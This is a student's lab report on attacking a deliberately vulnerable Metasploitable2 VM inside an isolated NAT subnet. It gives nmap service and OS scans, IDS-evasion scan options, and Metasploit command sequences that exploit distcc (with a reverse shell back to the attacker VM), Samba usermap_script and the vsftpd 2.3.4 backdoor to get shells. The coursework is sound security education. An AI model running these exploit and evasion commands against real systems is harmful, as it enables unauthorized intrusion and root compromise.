# Lab 4: Scanning and Reconnaissance

Wei Yuqing  魏宇晴

Student ID: 12311043

## 1 Task 1: Lab Environment Setup

The experiment was carried out with two virtual machines running under VMware Workstation, both attached to the same NAT subnet. The attacker is a Kali Linux VM (with nmap and the Metasploit Framework installed), and the target is the deliberately vulnerable Metasploitable2-Linux image.

### 1.1 Discovering the Target's IP Address

After logging into Metasploitable2 as user `msfadmin`, I ran `ifconfig` to read the machine's address. As shown in Figure 1, the target's `eth0` interface is assigned the internal address `192.168.138.130`. The Kali attacker sits on the same subnet at `192.168.138.131`.

<div align="center">
  <img src="screenshots/fig1_ifconfig_target.png" alt="ifconfig on Metasploitable2" />
  <br />
  <em>Figure 1: Target IP from ifconfig</em>
</div>

Before exploiting the target, I started PostgreSQL on Kali, initialized the Metasploit database, and opened `msfconsole`.

### 1.2 Gaining a Shell Through the DistCC Daemon

Metasploitable2 runs a DistCC daemon (`distccd`) that accepts compilation jobs over the network without any authentication. The `distcc_exec` module abuses this behavior to run an arbitrary command on the target. I loaded the module, pointed it at the target, and asked for a reverse shell back to Kali:

```
msfconsole
use exploit/unix/misc/distcc_exec
set RHOST 192.168.138.130
set LHOST 192.168.138.131
set payload cmd/unix/reverse
exploit
whoami
uname -a
```

The session opened successfully (Figure 2). Running `whoami` returned `daemon`, and `uname -a` reported `Linux metasploitable 2.6.24-16-server`, which also reveals the exact kernel version of the target.

<div align="center">
  <img src="screenshots/fig2_distcc.png" alt="DistCC exploit" />
  <br />
  <em>Figure 2: Exploitation of the DistCC daemon via msfconsole</em>
</div>

### 1.3 Command Injection Through Samba MS-RPC

I then moved to the Samba `usermap_script` flaw, a command-injection vulnerability in the username map script feature. The corresponding module was used in the same way:

```
msfconsole
use exploit/multi/samba/usermap_script
set RHOST 192.168.138.130
set LHOST 192.168.138.131
exploit
whoami
uname -a
```

Unlike the DistCC case, this time `whoami` printed `root` (Figure 3), meaning the injected command runs with the highest privileges on the target.

<div align="center">
  <img src="screenshots/fig3_samba.png" alt="Samba exploit" />
  <br />
  <em>Figure 3: Exploitation of Samba MS-RPC via msfconsole</em>
</div>

## 2 Task 2: Nmap Scanning

### 2.1 Detecting the Operating System and Service Versions

Three nmap scans were run against the target:

```
nmap -Pn -T4 192.168.138.130
nmap -Pn -O  192.168.138.130
nmap -Pn -sV 192.168.138.130
```

I had to add `-Pn` because Metasploitable2 does not answer ICMP ping probes; without it, nmap concludes "Host seems down" and skips the host entirely.

**Operating system.** `nmap -O` produced a confident match, reporting "Linux 2.6.9 - 2.6.33" (OS CPE `cpe:/o:linux:linux_kernel:2.6`). The Service Info line of `nmap -sV` likewise lists the OS as Unix/Linux. During exploitation, `uname -a` pinned the exact version to **Linux 2.6.24-16-server (Ubuntu 8.04)**.

<div align="center">
  <img src="screenshots/fig4_nmap_O.png" alt="nmap -O result" />
  <br />
  <em>Figure 4: nmap -O OS detection</em>
</div>

**Running services.** `nmap -sV` found over 20 open ports; key versions are listed below.

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 22/tcp | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0) |
| 23/tcp | telnet | Linux telnetd |
| 25/tcp | smtp | Postfix smtpd |
| 53/tcp | domain | ISC BIND 9.4.2 |
| 80/tcp | http | Apache httpd 2.2.8 ((Ubuntu) DAV/2) |
| 139/tcp | netbios-ssn | Samba smbd 3.X - 4.X |
| 445/tcp | netbios-ssn | Samba smbd 3.X - 4.X |
| 3306/tcp | mysql | MySQL 5.0.51a-3ubuntu5 |
| 5432/tcp | postgresql | PostgreSQL DB 8.3.0 - 8.3.7 |
| 6667/tcp | irc | UnrealIRCd |
| 8180/tcp | http | Apache Tomcat/Coyote JSP engine 1.1 |

<div align="center">
  <img src="screenshots/fig5_nmap_sV.png" alt="nmap -sV result" />
  <br />
  <em>Figure 5: nmap -sV scan result showing service versions</em>
</div>

A quick `nmap -Pn -T4` sweep (Figure 6) finished in about two seconds and lists the same open ports, but it carries no version information — it is only a fast port scan.

<div align="center">
  <img src="screenshots/fig6_nmap_T4.png" alt="nmap -T4 result" />
  <br />
  <em>Figure 6: nmap -T4 quick scan result (no version detection)</em>
</div>

### 2.2 Comparing the T1, T2 and T3 Timing Templates

nmap's `-T` option selects a timing template that controls how aggressively the scanner sends packets, trading speed against stealth. Each template sets a documented `scan_delay` (the minimum pause between probes); the values below come from the nmap timing-template documentation (`man nmap`).

| Flag | Name | scan_delay | Description |
|------|------|-----------|-------------|
| -T1 | Sneaky | 15 seconds | Very slow; designed to evade IDS |
| -T2 | Polite | 0.4 seconds | Reduces bandwidth usage; polite to the network |
| -T3 | Normal | none | Default timing; balances speed and reliability |

The essential trade-off is speed versus detectability. At `-T1` the long `scan_delay` spaces the probes so far apart that the traffic looks like scattered, unrelated connections and is very hard for an IDS to correlate into a scan. `-T2` is faster but still conservative with network resources, while `-T3` is the default that balances reliability against speed.

### 2.3 Evading Intrusion Detection with Stealth Scans

Each option defeats a different way an IDS spots a scan:

- **SYN scan (`-sS`)** — never finishes the handshake, so the service logs nothing. (Sends RST on the SYN-ACK instead of the final ACK.)
- **Slow timing (`-T0` / `-T1`)** — spaces probes far apart so they don't read as one burst.
- **Fragmentation (`-f`)** — splits packets so a whole-packet signature can't match.
- **Decoys (`-D decoy1,...`)** — mixes the real IP among spoofed sources so the attacker can't be identified.
- **`--randomize-hosts`** — shuffles scan order to avoid a sequential pattern.

All trade stealth for speed/coverage, which is why Section 2.1 used `-T4` — the target was a known lab VM, not a defended network.

## 3 Task 3: Why Metasploitable2 Should Stay on an Internal IP

My own results show why it must stay behind NAT — distcc gave a shell without auth, samba gave `root`, and `nmap -sV` listed vsftpd 2.3.4's backdoor, telnet, and MySQL 5.0, all with published exploits. Such a box must never be public because:

- **It would be compromised within minutes** — bots scan public IPs constantly, and these flaws need no skill to trigger (one samba command returned root in my lab).
- **It would expose the lab outward** — a NAT address like `192.168.138.130` limits access to my own subnet, keeping the attack surface contained.
- **The owner would be liable** — a hijacked box becomes a pivot for attacking others, with traffic appearing to come from its owner.

## 4 Task 4: Exploiting an Additional Vulnerability

### 4.1 Selected Vulnerability

**vsftpd 2.3.4 Backdoor Command Execution**

The vsftpd 2.3.4 source code was tampered with to include a backdoor: when an FTP username ending in `:)` is submitted, the server opens a shell listener on port 6200.

### 4.2 Exploiting with msfconsole

```
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST 192.168.138.130
exploit
whoami
touch WeiYuqing
ls -la WeiYuqing
```

As shown in Figure 7, the backdoor was triggered and a root shell was obtained. The file `WeiYuqing` was created on the target with the `touch` command and its existence confirmed with `ls -la`.

<div align="center">
  <img src="screenshots/fig7_vsftpd_msfconsole.png" alt="vsftpd exploit via msfconsole" />
  <br />
  <em>Figure 7: Exploitation of vsftpd 2.3.4 via msfconsole, showing touch WeiYuqing and file verification</em>
</div>

### 4.3 Exploiting with the Armitage GUI

I repeated the same attack through Armitage, the graphical front-end for Metasploit:

1. Added the target host `192.168.138.130` in Armitage.
2. Ran a scan on the host.
3. Set the exploit rank to **Poor** (via **Armitage → Set Exploit Rank → Poor**), then selected **Attacks → Find Attacks** and received the "Attack Analysis Complete" confirmation.
4. Right-clicked the host and chose **Attack → ftp → vsftpd_234_backdoor**.
5. Launched the exploit (with the default `cmd/unix/interact` payload, without a reverse connection) and obtained a root shell.
6. Interacted with the shell and ran `whoami`, `touch WeiYuqing`, `ls -la WeiYuqing`, and `uname -a`.

<div align="center">
  <img src="screenshots/fig8_armitage_analysis.png" alt="Armitage attack analysis" />
  <br />
  <em>Figure 8: Armitage "Attack Analysis Complete" dialog</em>
</div>

<div align="center">
  <img src="screenshots/fig9_armitage_shell.png" alt="Armitage shell after exploitation" />
  <br />
  <em>Figure 9: Exploitation of vsftpd 2.3.4 via Armitage, showing touch WeiYuqing and file verification</em>
</div>
